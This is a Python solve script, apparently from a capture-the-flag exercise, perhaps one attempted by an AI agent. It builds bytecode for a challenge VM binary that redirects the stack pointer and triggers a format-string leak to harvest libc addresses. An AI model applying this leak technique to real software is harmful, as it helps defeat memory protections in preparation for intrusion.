#!/usr/bin/env python3
import re
import subprocess
from pathlib import Path

BIN = Path("solve/attempt-codex-01/VirtualWorld")
PROG = Path("solve/attempt-codex-01/deep_format_leak_program.bin")
R0, R1, R2, R3, SP, IP = 0xF0, 0xF1, 0xF2, 0xF3, 0xFE, 0xFF
MASK = (1 << 64) - 1


def line(x): return x + b"\n"
def put(reg, val, size=8): return bytes([0x19, reg]) + val.to_bytes(size, "big")
def move(src, dst): return bytes([0x20, src, dst])
def push_bytes(bs):
    bs = bs[:8].ljust(8, b"\0")
    return bytes([0x11]) + int.from_bytes(bs, "little").to_bytes(8, "big")


def build(fmt):
    prog = []
    for i in range(0, len(fmt), 8):
        prog.append(line(push_bytes(fmt[i:i+8])))
    prog += [
        line(put(R0, (0x602018 - 0x6020e0) & MASK, 8)),
        line(move(R0, SP)),
        line(push_bytes((0x400540).to_bytes(8, "little"))),
        line(put(R0, 0, 1)),
        line(put(R3, R0, 1)),
        line(b"\x10"),
    ]
    return b"".join(prog)


def main():
    fmt = b".".join(f"%{i}$p".encode() for i in range(1, 90)) + b"\n"
    PROG.write_bytes(build(fmt))
    p = subprocess.run([str(BIN), str(PROG)], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=5)
    text = p.stdout.decode("latin1", "replace")
    print(text)
    vals = re.findall(r"0x[0-9a-fA-F]+", text)
    print("POSSIBLE_LIBC", [v for v in vals if v.startswith("0x7f")])


if __name__ == "__main__":
    main()
